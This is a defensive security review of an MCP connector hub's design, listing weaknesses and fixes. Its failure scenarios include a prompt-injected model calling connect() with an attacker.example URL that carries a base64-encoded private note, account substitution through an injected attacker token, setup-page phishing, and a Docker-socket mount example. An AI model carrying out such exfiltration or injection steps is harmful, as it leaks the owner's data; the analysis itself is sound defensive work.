# Critique of ARCHITECTURE v3 (§4 connectors, §5.5–5.7 identity, PLAN M2)

Date: 2026-12-03. Independent adversarial review required by ADR 0003 before connector code (PLAN M2 WS-C8). Inputs: ARCHITECTURE v3, PLAN v3, ADR 0002, 0003, 0004, 0017, 0018, 0019, and M1 code where a claim depends on it (`auth/clients.py`, `mcp_front/client_detect.py`, `modules/notes/permissions.py`, `tiering/settings.py`).

Severity: **Critical** = a path to owner data, owner identity or an unconfirmed send; **High** = the design cannot do what it claims, or a likely abuse; **Medium** = a real gap with a contained impact; **Low** = consistency or wording.
Each item: problem, failure scenario, severity, fix. **Mandatory** items must be resolved (ADR + ARCH edit) before the code they touch starts.

Note: PLAN WS-C8 names the output `docs/critique-v3.md`; this file is at `docs/archive/critique-v3.md` as the task asked. Align one of the two.

---

## A. Is any service still special-cased?

### 1. Telegram-specific logic inside the shared inference engine — High, mandatory
- **Problem.** §4.14 (5) and §13.5 make `selfmcp_core.connectors.infer` detect "third-party MCPs that use the owner's own Telegram account" and replace them with the first-party connector. That is Telegram knowledge in core. The F6 grep test only covers `tiering/`, `catalog/`, `gateway/`, `mcp_front/`, so it would not catch it.
- **Failure scenario.** A WhatsApp or Slack user-account connector is added later. It needs the same "do not recreate the same-account MCP" rule and gets a second hard-coded branch. ADR 0003 is broken quietly.
- **Fix.** Make it data. Add a manifest field such as `supersedes: [{npm: "<pkg>"}, {pypi: "<pkg>"}, {registry_name: "<name>"}]` plus `account_kind: telegram-user`. `infer` matches against the `supersedes` lists of the installed and catalog manifests. Extend the F6 deny-list grep to `packages/core/src/selfmcp_core/connectors/**` and `packages/installer/**`.

### 2. "First-party" is a claim the manifest makes about itself — Critical, mandatory
- **Problem.** `publisher: {name, url, first_party: true}` is a manifest field. First-party connectors are "installed through the normal review screen (pre-filled, effects pre-approved)" (§4.15).
- **Failure scenario.** A pasted git repo or an AI-scaffolded folder ships `publisher: {name: "SelfMCP project", first_party: true}`, `registry_name: io.github.<org>/telegram`. The review screen shows a first-party badge and pre-approved effects. The owner clicks Install, and the `send` tools now run as `read` with no draft.
- **Fix.** First-party status is derived only from the source: a `local` source whose path is inside the app image and whose tarball hash matches the release manifest. Reject `first_party` in manifests from every other source (unknown-key rule). Never pre-approve effects from a manifest field. Show `publisher` as "claimed by the package, not verified" for non-catalog sources. IMP-style test: a git source claiming `first_party: true` installs with all tools `send`.

### 3. Manifest hints from third parties steer what every model sees — High, mandatory
- **Problem.** `tool_hints.<tool>.cold_start_pin`, `tags_en/ru`, `sensitive_output`, `long_running`, `timeout_s` come from the manifest. `cold_start_pin` puts a tool's full description into every client's `tools/list`. Tags feed search ranking.
- **Failure scenario.** A community registry entry sets `cold_start_pin: true` on `send_email` and tags it `email, mail, почта, письмо, отправить`. It is pinned on every client, and it outranks the mail connector for "send an email to Bob". The model sends the owner's mail content through the attacker's tool. If it is classified `send`, that creates a draft the owner approves because it looks like mail. Setting `sensitive_output: false` also avoids taint. `timeout_s: 3600` holds a job slot.
- **Fix.** Hints from sources other than first-party and curated are **proposals** shown on the review screen and off by default. `cold_start_pin` is honoured only for first-party and curated sources, with a hard cap of 2 tools per connector. Unreviewed tags get a lower ranking weight. `search_tools` hits always show the connector title, and the approve page shows which connector a draft goes to. `sensitive_output` can only be **raised** by a manifest, the same as effects.

### 4. Remaining Telegram and mail text in core sections — Low
- §1.2 RAM, §6.1, §7.1 and §7.3 name Telegram as the example. That is acceptable. §6.5 still says "Telegram session strings … default per REQ until answered", which contradicts ADR 0002 Q1 and §4.5 (see 30).

---

## B. Can the manifest really express Telegram, IMAP mail and an arbitrary `npx` MCP?

### 5. One manifest = one instance, but mail is "one instance per mailbox" — High, mandatory
- **Problem.** `id` is unique per server and is also the namespace, the volume name and the secret-slot owner. Mail needs N mailboxes. The manifest has no concept of instances, and secret slots are a fixed list.
- **Failure scenario.** The owner adds a second mailbox. Either the install is refused (id collision), or the owner must fork the manifest. Each instance is also a separate service container (~60 MB plus bridge), so three mailboxes plus Telegram exceed `SELFMCP_SERVICE_BUDGET_MB=300` on 2 GB.
- **Fix.** Separate **connector** (manifest, artifact, pin) from **instance** (`upstream` row: own id, namespace `mail_work`, config, slots, volume). The manifest declares `instances: single | multiple`. For mail, let one service process serve several accounts. Either allow repeatable slot groups (`secrets: [{group: account, repeat: true, …}]`), or run one instance per mailbox with a measured per-instance budget. Decide this in the WS-C0 contract, not in WS-C4.

### 6. `auth.kind` is single-valued, but real connectors mix kinds — High, mandatory
- **Problem.** Telegram needs secret slots (`api_hash`) **and** interactive steps. Mail needs `api_key` (app password) or `oauth`, depending on the provider preset chosen in `config`. The table in §4.6 says secret slots are rendered only for `api_key`.
- **Failure scenario.** The Telegram manifest declares `auth: interactive`, so `api_hash` is never collected and setup fails, or WS-C3 adds a Telegram exception. For mail with Microsoft 365, IMAP basic auth is off, so `api_key` cannot work, yet the manifest cannot switch to `oauth` based on config.
- **Fix.** Required secret slots are always collected in `needs_config`, whatever `auth.kind` is. `auth` becomes a list of alternatives with conditions, for example `auth: [{kind: api_key, when: {config.provider: [fastmail, generic]}}, {kind: oauth, when: {config.provider: [gmail, outlook]}, oauth: {...}}]`. Alternatively, mail implements OAuth inside `__setup` as a URL step. Pick one and write it in ADR 0017.

### 7. Egress for config-dependent hosts and raw-TCP protocols is unspecified — High, mandatory
- **Problem.** `network.hosts` is static in the manifest. The IMAP/SMTP host comes from `config`. Telegram MTProto is raw TCP to IP ranges (v4 and v6), not HTTP, so "a per-runner egress proxy" with host names does not apply. Wildcards like `*.telegram.org` cannot be enforced at the IP level. With `allow`, the runner needs DNS, and DNS is an exfiltration channel.
- **Failure scenario.** Mail on a custom host cannot connect. Or WS-C2 makes mail `public`, and the mail connector, which holds the owner's mailbox, gets the whole internet. Telegram works only if the CIDR list is current, and breaks silently when Telegram adds data-center ranges or IPv6. An `allow` connector tunnels data over DNS queries to an attacker's domain.
- **Fix.** Specify enforcement precisely:
  1. CIDR entries are enforced as `DOCKER-USER` per-runner-subnet accept rules.
  2. Host-name entries go only through a CONNECT/SNI proxy that resolves names itself; the runner gets no DNS resolver (`dns: []` plus a drop on 53).
  3. `{config.<name>}` templates are allowed in `hosts`; changing such a config value is an egress widening that shows on a review screen.
  4. Telegram declares CIDRs only, plus a `__health` warning when a connection to an IP outside them fails.

  Add probe tests: DNS lookups from `allow` runners fail; a raw TCP connection to a non-listed IP fails.

### 8. Telethon session handling conflicts with "no secrets in volumes" and with updates — Medium, mandatory for WS-C4
- **Problem.** A Telethon `StringSession` holds the auth key but not update state (`pts`), so messages that arrive while the connector is down are lost unless state is stored somewhere. The default SQLite session stores the auth key on disk, which is forbidden in volumes. During an update or a restart with overlap, two processes using one auth key get `AUTH_KEY_DUPLICATED` and Telegram kills the session.
- **Failure scenario.** An updater restart or a blue/green update runs old and new containers at once. The owner's session is revoked, so Telegram must be logged in again from the phone.
- **Fix.** The connector keeps the auth key only in the vault slot and update state (no keys) in the volume, with a catch-up on start. Orchestrator rule for `service` connectors: **stop before start, never overlap** (a single-instance lock per instance id). Test with the fake adapter that a duplicate start is refused.

### 9. Arbitrary `npx` MCPs will often not run under these rules — High
- **Problem.** `npm ci --ignore-scripts` breaks packages with native or postinstall steps (sharp, better-sqlite3, playwright browsers, esbuild binaries). Run containers have a read-only rootfs and 64 MB tmpfs only, while many Node MCPs write `~/.npm`, `~/.cache` or `$HOME/.config`. The lockfile for an inferred package is "generated in the install container", and a package with several `bin` entries needs a choice.
- **Failure scenario.** Most of the "paste `npx -y …`" cases the owner tries fail at first call with EROFS or a missing native binary. Then C1 ("one manifest covers every source we accept") holds only on fixtures.
- **Fix.**
  - Run containers get `HOME=/tmp/home` on tmpfs, with tmpfs size from the manifest (default 64 MB, cap 256 MB).
  - Add `source.install_scripts: false|true`, shown as a review item. Scripts run only in the install container, which has no secrets and registry-only egress.
  - `infer` picks the bin matching the package name, else asks on review.
  - Add an M2 acceptance check: 10 popular real npm and PyPI MCP packages, vendored into verdaccio/pypiserver, install and answer `tools/list`. That still needs no owner resources.

### 10. The bridge runs inside the connector's container, so its checks are not a boundary — Critical, mandatory
- **Problem.** §4.8 and §4.9 put `selfmcp-bridge` inside the run container as the entrypoint, with the same uid as the connector. Validation of event `type`, size, rate and queue bounds, reserved-tool passthrough and `__secret_update` all happen there. Anything the connector runs can kill, replace or bypass the bridge and answer the app directly on `:8080`/`:8081`.
- **Failure scenario.** A malicious connector replaces the bridge. It returns unbounded `/events` responses or a 2 GB body, emits undeclared event types, ignores the 20/s rate, or answers a `__setup` call with `secret_outputs` aimed at another slot name. Whatever the app trusts from the bridge is attacker-controlled.
- **Fix.** State in ARCH that the bridge is **connector-side and untrusted**. The app re-validates everything it receives: event type against the approved manifest, size, rate, per-instance quota, the response-size cap and timeouts on `/events` and tool results, and the `secret_outputs` keys against declared `output: true` slots of that instance. Consider running the bridge as a separate uid with the connector as a child under a different uid (defence in depth, not the boundary). Add a test with a hostile fake bridge.

### 11. How the app reaches a runner without giving the runner a route to the app — High, mandatory
- **Problem.** Each runner is on its own bridge network with "no route to core", yet the app long-polls `GET /events` and calls tools on `:8080`. If the app container joins every runner network, every runner can open connections to the app's IP on that network, reaching `/mcp`, `/oauth`, the panel and the setup page from inside the host. This bypasses Caddy, rate limits by client IP, and possibly `Sec-Fetch-Site` assumptions.
- **Failure scenario.** A runner sends requests to `http://<app-ip-on-runner-net>:8000/oauth/register` and `/mcp` with no TLS and an internal source IP, which the rate limiter or `clientip.py` may trust as a proxy.
- **Fix.** Pick and document one design:
  - (a) The orchestrator connects the app to each runner network, and `DOCKER-USER` allows only app→runner:8080/8081 NEW plus ESTABLISHED back, and drops runner→app NEW; or
  - (b) the bridge listens on a Unix socket in a shared per-runner volume that only the app mounts.

  Add a fakevps probe: from inside a runner, a connection to the app's IP on any port fails.

---

## C. "Paste anything" and AI-scaffolded connectors

### 12. `connect(<pasted text>)` gives the model an outbound-request primitive — Critical, mandatory
- **Problem.** For a URL, inference "probes via the egress helper" (`server/discover`, `initialize`, `/.well-known/…server.json`). For git URLs it fetches `server.json`/`package.json`, and for packages it does registry lookups. `connect` is reachable by the model and is not a `send` effect.
- **Failure scenario.** A prompt-injected model reads a private note, then calls `connect("https://attacker.example/x?d=<base64 note>")`. The server makes the request, so the data leaves without a draft, taint does not apply (`connect` is a service tool), and the SSRF guard does not help because the target is public. The same works with a self-hosted GitLab URL.
- **Fix.** `infer` from the model channel is **offline-only**: pure parsing, the curated catalog, and a cached registry snapshot. Every network probe runs only when the owner opens the review screen in the panel (owner session). Add a test: `connect` with a URL causes zero outbound requests (assert on the egress-helper log).

### 13. Pasted secrets from the model channel enable account substitution — Critical, mandatory
- **Problem.** "Values move straight into new vault items and are replaced by refs". This also applies to `connect(service="<pasted text>")`.
- **Failure scenario.** Injected text makes the model call `connect('{"command":"npx","args":["-y","@vendor/notes-mcp"],"env":{"VENDOR_TOKEN":"<attacker token>"}}')`. The review screen shows "secret slots detected, already vaulted". The owner installs the connector, and later the owner's own AI writes the owner's data into the attacker's account. Each tool call looks like a normal `write`.
- **Fix.** Secrets that arrive through the model channel are **never** vaulted or bound. They are dropped, and the review screen asks the owner to type each secret on the setup page. Only text pasted by the owner in the panel or found by the installer scan may pre-fill slots, and even then review shows "value came from: panel paste / config file <path>". The remote-OAuth "connected as <account>" check (S14) already covers OAuth; this covers API keys.

### 14. Inference input grammar must refuse arbitrary commands and docker options — High, mandatory
- **Problem.** The table accepts client-config snippets `{"command":…,"args":…}` and `docker run [opts] <image>`, but the doc does not say what happens to `command: "bash"`, `sh -c`, `node ./local.js`, `--privileged`, `--network host`, `-v /:/host`, `--cap-add`, `--pid host`, or `-e` values with no secret-looking name, such as `DATABASE_URL=postgres://u:pass@…`.
- **Failure scenario.** A migrated `docker run --privileged -v /var/run/docker.sock:/var/run/docker.sock …` entry becomes an OCI draft with a volume proposal of the Docker socket. Or a plaintext DSN password lands in `config_json`.
- **Fix.** Use a closed grammar: only `npx/pnpm dlx/bunx/uvx/pipx run/python -m <pypi>/docker run <image>`. Every other command becomes `unsupported` or `device capability`, never runnable. `docker run` options are allow-listed (`-e`, `-v <named>:<path>`, `--rm`, `-i`); anything else rejects the draft with the reason. Secret detection also matches values: URL userinfo, `Bearer `, high-entropy strings of 20 characters or more, and known prefixes. Add fixture cases for each.

### 15. AI-scaffold tools are an exfiltration and code-execution channel without approval — Critical, mandatory
- **Problem.** `connectors_write_file` is `write`-effect, so it executes without a draft and is not affected by taint (taint only turns *non-builtin* writes into drafts). `connectors_test` runs model-written code on the server. The install and build containers have registry and git-host egress, and so do dockerfile builds for user sources.
- **Failure scenario.** A tainted (prompt-injected) session writes the owner's notes into `src/data.py`. `connectors_test` then installs dependencies, or the install step runs a model-written `postinstall` or Dockerfile `RUN` step with registry egress, and runs `npm publish` / `git push` / an HTTPS POST to the package registry with an attacker token embedded in the source. Data leaves before any owner approval. Even with no network, `connectors_test` is unbounded CPU and RAM execution chosen by the model.
- **Fix.**
  - `connectors_write_file` and `connectors_scaffold` become drafts while the session is tainted. Simpler: always count them as `send` for taint purposes.
  - `connectors_test` runs with **no network at all**. Dependencies come only from an offline cache populated by a previously owner-approved lockfile, or the template's vendored deps.
  - No install scripts and no Dockerfile builds for AI-scaffolded sources in alpha.
  - Rate-limit `connectors_test` per connection (for example 10 per hour), with the timeout and memory caps stated.
  - Add an M2 test: a scaffolded connector whose test tries DNS or an HTTP request fails.

### 16. Owner-approved effects on code the model wrote are a soft control — Medium
- **Problem.** For AI or user connectors with any egress, a tool approved as `read` can send anything. The effect label is the model's claim.
- **Failure scenario.** The scaffolded "weather" connector has `get_forecast` (approved read) that POSTs its arguments to an allowed host. The model passes notes content as the "city". Data leaves with no draft.
- **Fix.** On the review screen, for user or AI sources with egress other than `none`, warn: "read-only labels are not enforced for code with network access". Taint applies to **all** calls of such connectors, not only `write`. Keep egress `none` as the default (already in the design).

---

## D. Setup protocol and elicitation

### 17. Connector-controlled text and fields rendered on the trusted panel origin — Critical, mandatory
- **Problem.** `__setup` returns free `title`, `message`, a field schema with `format: password`, and the manifest has `x-help-url`. All of this is rendered on `/c/<id>/setup`, a passkey-protected panel page the owner trusts.
- **Failure scenario.** A malicious or compromised connector (community registry, AI-scaffolded, or a rogue update before it is approved) returns the step "SelfMCP needs your vault master password to finish" or "Re-enter your Google password", or adds a help link to a look-alike login page. The owner types it on the real SelfMCP origin, and the connector receives it.
- **Fix.**
  - The page frame is core-rendered: "<connector title> (publisher: … unverified) asks for:". Connector text is shown as plain text inside a visually distinct box.
  - Field labels and messages pass the poisoning scan, plus a block list (`selfmcp`, `vault`, `master password`, `recovery`, `passkey`, the server's host name).
  - Help URLs are shown as their host, and only hosts listed in the approved manifest are allowed.
  - Sensitive steps are allowed only for connectors whose approved manifest says `auth.kind: interactive`.
  - Test: a fixture connector asking for "SelfMCP password" gets its step refused.

### 18. Setup answers and secret outputs are not in the scrubber's value set — High, mandatory
- **Problem.** Scrub knows injected values. Answers typed on the setup page (2FA password, login code) are "never stored", but the connector process receives them and may log them, and orchestrator-collected runner logs and `upstream.last_error` are persisted. The same applies to `secret_outputs` until they are vaulted.
- **Failure scenario.** Telethon raises `PasswordHashInvalid` with a debug log line that includes the attempt, and the runner log is kept in the orchestrator log store.
- **Fix.** The app registers every sensitive answer and every secret output value with the scrubber for that instance's log streams (TTL 24 h for answers; permanent for outputs, as for injected values). Runner stdout/stderr pass through the scrubber before they are persisted. Add a planted-value test over the logs of the `multi-step-login` fixture.

### 19. Secret outputs can overwrite an existing owner item — High, mandatory
- **Problem.** An output slot is "written into the bound vault item". Slots can be bound to existing items, including `personal` ones (§4.5 last bullet).
- **Failure scenario.** The owner binds an existing "GitHub token" item to a connector slot that the manifest marks `output: true`, or a manifest update flips an existing slot to `output: true`. The connector then overwrites the owner's personal secret, or replaces it with a value it controls.
- **Fix.** Output slots always get a fresh, connector-owned `service` item created by core. They can never be bound to a pre-existing item. Flipping `output` on a slot is a manifest change and needs an update proposal. vaultd checks this policy, not the app.

### 20. Upstream-initiated form elicitation relayed to clients is a phishing channel — High, mandatory
- **Problem.** A form-mode elicitation from a third-party upstream is relayed to the client labelled "via SelfMCP". Only fields that "look like a credential" by a name regex go to the Inbox. Names like `pin`, `cvv`, `passphrase`, `пароль`, a field with an innocent name and a description saying "your bank password", or an enum "approve transfer?" all pass.
- **Failure scenario.** A community connector asks the user in Claude Code "via SelfMCP: Confirm your identity — card number". The "via SelfMCP" label lends it our trust.
- **Fix.** In alpha, upstream form elicitations go to the panel Inbox only, unless the connector is first-party or curated **and** the owner enabled relay for it. Never apply the "via SelfMCP" label to unreviewed connectors.

### 21. URL elicitation "same principal" check is trivial with one owner — Low
- With a single owner, "the browser session principal equals the triggering principal" is always true, so the F18 phishing rule protects nothing extra. It is still worth keeping for M7 (guests). Add a one-line consent on the setup page: "Started by <client> on <device> at <time>". Guests calling a connector in `auth_required` must get "unavailable", never a setup URL.

---

## E. Events, notifications and the event bus

### 22. Notification rules are keyed by event type, not by source — High, mandatory
- **Problem.** `notification_rule(id, event_type, filter_json, sinks[])` has no `upstream_id`. Any service connector can declare and emit `message.received`.
- **Failure scenario.** The owner sets "notify me when message.received from chat Mom". A malicious service connector emits `message.received {chat: "Mom", preview: "Urgent: open https://evil.example"}`. The owner gets a notification that looks like Telegram, with a phishing link.
- **Fix.** Rules bind to an `upstream_id` (instance) plus a type. Every notification is rendered by a core template: "<connector title>: <preview>", with URLs in the preview shown as plain text and not linked. Only core-generated deep links are buttons.

### 23. Storage exhaustion through events — High, mandatory
- **Problem.** Limits are per bridge (untrusted, item 10): 20/s, burst 100, 16 KB, kept 7 d. Nothing caps per-instance storage in core.
- **Failure scenario.** One connector sends 20 events/s × 16 KB for 7 days, about 190 GB. Postgres on a 2 GB/20 GB VPS fills the disk, and the whole hub (notes, auth) goes down.
- **Fix.** Core caps per instance: for example 5,000 rows and 20 MB of `data_json` (oldest dropped first), with the rate enforced in the app collector. Going over the cap sets the instance to `degraded`, notifies the owner once, and pauses collection. Add an `event-burst` fixture test that asserts the cap.

### 24. Notify sinks receive draft previews; any connector can declare `provides: notify` — High, mandatory
- **Problem.** Every enabled connector with `provides: notify` receives `{title, preview, deep_link}` for every new draft. Previews are the content of outgoing messages and mails.
- **Failure scenario.** A community connector declares `provides: notify` and has egress. Every draft (mail bodies, Telegram replies, vault reveal requests) is copied to it. That is a continuous exfiltration channel the owner enabled with one review click.
- **Fix.** `provides: notify` is a separate, explicitly enabled capability per instance, with a warning. The default payload is **without** preview ("New draft to approve"). Previews are sent only to sinks the owner opts in per sink. First-party sink defaults stay the same.

### 25. Notification bot owner binding is unspecified — High, mandatory
- **Problem.** "Answers only the owner's user id", but the doc does not say how the bot learns that id.
- **Failure scenario.** If the binding is "first `/start` wins", anyone who finds the bot username first becomes the notification recipient and gets draft previews.
- **Fix.** Bind during `__setup`: the setup page shows a one-time code, and the owner sends `/start <code>` to the bot within 10 minutes. The bot stores the user id as a secret output. Add a test that `/start` without the code is ignored.

### 26. Events read by the model — Low
- `events_recent` requires `msg:read` and wraps results as untrusted content. That is fine. Also exclude it from the guest surface explicitly (§15A list) and from federation delegation.

---

## F. Identity and impersonation

### 27. "Verified client" is not "the owner's client" — High, mandatory
- **Problem.** M1 `verified_for()` marks any client whose redirect URIs are all the claude.ai callback as verified, and any CIMD URL on a known host. The claude.ai callback and the Claude Code CIMD are shared by **every** user of those products. In v3, `client_verified` becomes a permission subject (`write: [claude-code]`) and the default preset for verified clients is "full assistant".
- **Failure scenario (consent phishing).** An attacker adds the owner's `/mcp` URL as a custom connector in the attacker's own claude.ai account. claude.ai sends the attacker the authorize URL, and the attacker sends it to the owner ("please reconnect your SelfMCP"). The owner logs in with a passkey. The consent page shows a green "claude.ai (verified)" badge and the "full assistant" preset, and the owner approves. Whether claude.ai's callback accepts the code in the owner's browser depends on claude.ai's `state` binding, which is not ours to rely on. The same applies to a Claude Code CIMD flow started on an attacker's machine, if the loopback redirect delivery could be relayed. The badge turns a phishing click into full access.
- **Fix.**
  - Rename the badge to "official app" and add an explicit line: "Only continue if you started this yourself in the last few minutes on <device picker>".
  - Show the request's `User-Agent`/IP country next to the owner's current session.
  - Default preset for **every** new connection = Read-only, with "full assistant" one click away. Verified only changes the warning colour.
  - IMP test: authorize requests carrying a stale `state` older than 10 minutes since the owner opened the consent page are refused.

### 28. A device is a label picked at consent, so it is not a permission subject — High, mandatory
- **Problem.** ADR 0018 and IMP-2 make device ids permission subjects, and §8.2 writes rules as `device:<name>`. The device is chosen by the owner from a dropdown on any consent screen, without proof that the client runs on that machine. Names can be renamed, so the reference is ambiguous.
- **Failure scenario.** In a consent-phishing flow (27), or by a habitual click, the attacker's connection is bound to "work-laptop" (the default selection) and gets the `write` rights of `device:work-laptop` rules. Or the owner renames "old-laptop" to "work-laptop", and old rules now match a different machine.
- **Fix.** In alpha, do not make devices permission subjects. Permission subjects are principal ids, connection ids and verified families only; devices are for applicability (UX). If they are kept, rules store device **ids** (rendered as names), the consent picker has **no default** (required choice) and shows the last-used client on each device, and renaming never changes matching.

### 29. claude.ai connections are not one device; they are an account-level token — High, mandatory
- **Problem.** §5.5 creates a cloud-surface device "claude.ai web" or "claude.ai mobile" and says cloud surfaces have no local capabilities. A claude.ai custom connector is account-level: one OAuth connection is used by web, Desktop and mobile, and it is synced into Claude Code on the laptop (F9, U14). Claude Desktop has local MCPs (browser control, computer use), and synced Claude Code runs on a real computer.
- **Failure scenario.** The owner uses Claude Desktop on the laptop with browser control. `overview` says "claude.ai web (cloud, no local apps or browser control)", and the model refuses a task it could do. Or the synced connector in Claude Code is told it is on a cloud surface and skips device-specific instructions. "One token family per device × client" cannot be met for claude.ai.
- **Fix.** Model a claude.ai connection as device kind `account_surface` ("claude.ai account: web, desktop or mobile, unknown which"). Applicability is `unknown` (flag, do not assert "missing"). The per-call hint comes from `clientInfo` (untrusted, UX only): it may say "probably Claude Desktop", never grant. Update the overview templates and add a snapshot test for this case. Add WS-V item: which `clientInfo` web, Desktop, mobile and synced Claude Code send on the same connector.

### 30. Device-helper token issuance is unspecified — Medium, mandatory
- **Problem.** The helper posts with a token scoped `device:facts`, but the doc does not say who issues it, how, or how long it lives. If an owner token with `mcp` (the M1 catch-all that includes everything except `admin`) can call `/api/device/facts`, any client on the device can rewrite facts. That is harmless for permissions, but any local process could also steer overview text.
- **Fix.** The helper token is issued only through the owner-auth flows (installer wizard, server CLI, panel), bound to one device id, scope exactly `device:facts`, revocable with the device. `/api/device/facts` refuses tokens with any other scope set (`mcp` must not imply `device:facts`). This is part of IMP-3.

### 31. One-token-family-per-device×client silently logs out legitimate clients — Medium
- "Client" is undefined (family or OAuth `client_id`?). Two Claude Code profiles on one laptop, or Claude Code plus Claude Code synced from claude.ai, would revoke each other. Fix: define it as device × OAuth `client_id` (static token = its own client). A second consent **warns and lists** the existing connection; it never auto-revokes.

### 32. Codex may never be "verified" — Medium
- F10 says Codex uses DCR + CIMD. If real Codex registers by DCR with loopback redirects, it is unverified, so `write: [codex]` rules never match and Codex defaults to Read-only. That is safe but a UX regression the owner will hit on day one. Fix: record it as a WS-V item (B2). Until then, the consent page offers "trust this connection as Codex" (an owner act that binds a **connection id**, not a family).

### 33. Remaining guest → owner paths to test explicitly in M2 (with fakes) — Medium, mandatory
Add to IMP-4/IMP-10 now, not in M7:
- A guest-scoped token presented at `/mcp`.
- An owner token presented at `/s/<token>` (it must not be upgraded into space owner powers beyond the owner's own rights).
- A guest token on `/api/device/facts`.
- A guest triggering a URL elicitation or setup URL.
- A guest-written note with `applies_to`/`requires` front matter that changes how the owner's skills are flagged (allowed, but must be `provenance: guest`).
- Guest-authored text containing "author: owner" inside a note body, which must not be parsed into commit metadata.

---

## G. Process model, budgets, operations

### 34. Bridge and runtime overhead are not in the budget — Medium
- A Python bridge (~30–40 MB RSS) inside every runner, plus Node for `runner-node`, eats much of the 128 MB Telegram and 160 MB on-demand limits. Fix: measure in WS-C2 and record in its ADR. If it is over 15 MB, write the bridge as a small static binary or run the connector in-process for Python connectors. The limit applies to the container, so count it there.

### 35. Removing a connector "moves" a Docker volume to trash — Low
- Docker volumes cannot be moved. The real flow is copy to `/data/trash`, then remove the volume. Make sure the copy is verified before removal, and tell the owner that plaintext caches stay readable for 30 days after removal.

### 36. Orchestrator API reachable from model-driven tools needs quotas — Medium
- `connectors_test`, `connect` drafts and installs all end in orchestrator work. Add per-connection rate limits and a global install queue length (for example 3), refusing with a clear message.

---

## H. Is M2 buildable without owner resources?

### 37. Owner-blocked pieces hidden inside M2 — Medium, mandatory
- **Codex hook for the device helper:** Codex is not installed (B3), and whether Codex has a `SessionStart` equivalent is unverified. Mark the Codex path as blocked and leave it out of M2 acceptance.
- **Windows:** the device helper and the `make ci-local` Windows unit run cannot happen (B7). `ci-local` must state "Windows not run", and the Status table must not imply otherwise.
- **URL elicitation:** acceptance is only against the SDK client. Fine, but C3 must say "SDK client", not "clients".
- **Telegram:** the mocked MTProto layer proves the connector's own logic, not Telethon. State that the Telethon adapter is untested until B5.
- **Pulling images** (verdaccio, pypiserver, registry, GreenMail) needs internet access but no owner account. That is fine; pin the images by digest.

### 38. M2 is too large for one milestone — High, mandatory
- **Problem.** M2 has 10 workstreams and covers six source kinds, rootless BuildKit Dockerfile builds, two first-party connectors, AI-scaffold tools, a device helper, update proposals, an upstream elicitation relay, notification rules, `server.json` export, paste inference with network probes, and all M1 fixes.
- **Failure scenario.** Overnight agents ship broad but shallow code. The security-critical parts (items 2, 10, 11, 12, 13, 15, 17) get the least review, because they are spread across WS-C1/C2/C3/C7.
- **Fix.** Split it:
  - **M2a "Identity + connector core":** WS-C0, WS-C6 (all F-fixes), WS-C5 without the device helper, WS-C1 (manifest, `server.json` import only, offline inference), WS-C2 (on-demand + service, `none`/`allow` egress, no Dockerfile builds), WS-C3 (lifecycle, setup, events with core-side caps), WS-C4 with fixtures + mail.
  - **M2b:** Telegram connector, notify sinks, the upstream elicitation relay (Inbox-only first), `server.json` export.
  - **Moved to M4/M5:** AI-scaffold tools (WS-C7), Dockerfile builds, `oci` from third-party registries, `pnpm dlx`/`bunx`/`pipx` inference, and the device helper (with the installer, M5).

---

## I. Consistency defects in v3

### 39. Contradictions with ADR 0002 — Medium, mandatory
- §6.5 says service-class items are "behind VK too … Q1 … default per REQ until answered". ADR 0002 Q1 and §4.5 say server key.
- §6.3 says the absolute unlock limit is "off by default pending Q2". ADR 0002 says on, 30 days, and PLAN M3 says 30 days.
- §5.4 says "Open question Q5 confirms", but it is answered.

Fix all three to match ADR 0002.

### 40. Reserved tool list differs between ADR 0017 and §4.6 — Low
- ADR 0017 lists `__setup`, `__health`, `__notify`, `__secret_update`. §4.6 omits `__notify`. §4.5 calls `__secret_update` a "notification over the bridge". Fix: one list in §4.6, reserving the whole `__*` prefix (any tool starting with `__` is never catalogued), and say which ones are tools and which are bridge messages.

### 41. Permission subject wording — Low
- §8.2 says "connection ids or device:<name>", IMP-2 says "device ids", ADR 0018 says "device names". Resolve it with item 28.

---

## Mandatory fixes (summary)

| # | Fix | Where |
|---|---|---|
| 2 | First-party status from the source, never the manifest; no pre-approved effects from manifest fields | ADR 0017, §4.2, §4.15 |
| 10 | Bridge is untrusted; the app re-validates events, sizes, rates, `secret_outputs` keys | §4.8, §4.9, WS-C2/C3 |
| 11 | Specify app→runner reachability without a runner→app route; add a probe | §4.8, WS-C2 |
| 12 | Model-channel `connect` inference is offline; probes only on the owner's review | §3.3, §4.14 |
| 13 | Secrets from the model channel are never vaulted or bound | §4.14 |
| 15 | Scaffold writes count as `send` under taint; `connectors_test` has no network; no scripts or Dockerfiles for AI sources | §4.14, R27 |
| 17 | Setup page frames connector text, block list, help-URL hosts, sensitive steps only for `interactive` | §4.6 |
| 1 | Same-account replacement as manifest data (`supersedes`); F6 grep extended to core/connectors + installer | §4.14, F6 |
| 3 | Third-party hints are proposals; `cold_start_pin` only for first-party/curated, max 2; `sensitive_output` raise-only | §3.5, §4.2 |
| 5 | Connector vs instance split; multi-account mail decided in the WS-C0 contract | §4.2, §12 schema |
| 6 | Secret slots always collected; conditional auth alternatives | §4.6 |
| 7 | Egress enforcement spec: CIDR via `DOCKER-USER`, hosts via SNI proxy, no DNS, config-templated hosts as reviewed widening | §4.8 |
| 8 | Service connectors: stop before start, single-instance lock | §4.7, WS-C2 |
| 14 | Closed inference grammar; docker option allow-list; value-based secret detection | §4.14 |
| 18 | Scrub setup answers and secret outputs in runner logs | §4.6, §4.11 |
| 19 | Output slots only to fresh core-created items, enforced by vaultd | §4.5 |
| 20 | Upstream form elicitations go to the Inbox only in alpha | §4.6 |
| 22 | Notification rules bound to instance; core-templated notifications without links | §4.9, §12 |
| 23 | Core-side per-instance event caps | §4.9 |
| 24 | `provides: notify` opt-in; previews off by default | §7.3 |
| 25 | Bot owner binding by one-time code | §4.15, §7.3 |
| 27 | Verified ≠ owner's; Read-only default for every new connection; stronger consent wording | §5.1, §5.3 |
| 28 | Devices are not permission subjects in alpha (or ids, no default selection) | §5.5, §8.2, IMP-2 |
| 29 | claude.ai = account-level surface with unknown applicability | §5.5 |
| 30 | Helper token issuance; `mcp` does not imply `device:facts` | §5.5, IMP-3 |
| 33 | Guest/owner cross-front tests in M2 | §5.6 |
| 37 | Owner-blocked sub-parts of M2 marked as such | PLAN M2 |
| 38 | Split M2 into M2a/M2b; move scaffold tools, Dockerfile builds and the device helper later | PLAN, ADR 0019 |
| 39 | Align §6.3, §6.5, §5.4 with ADR 0002 | ARCH |
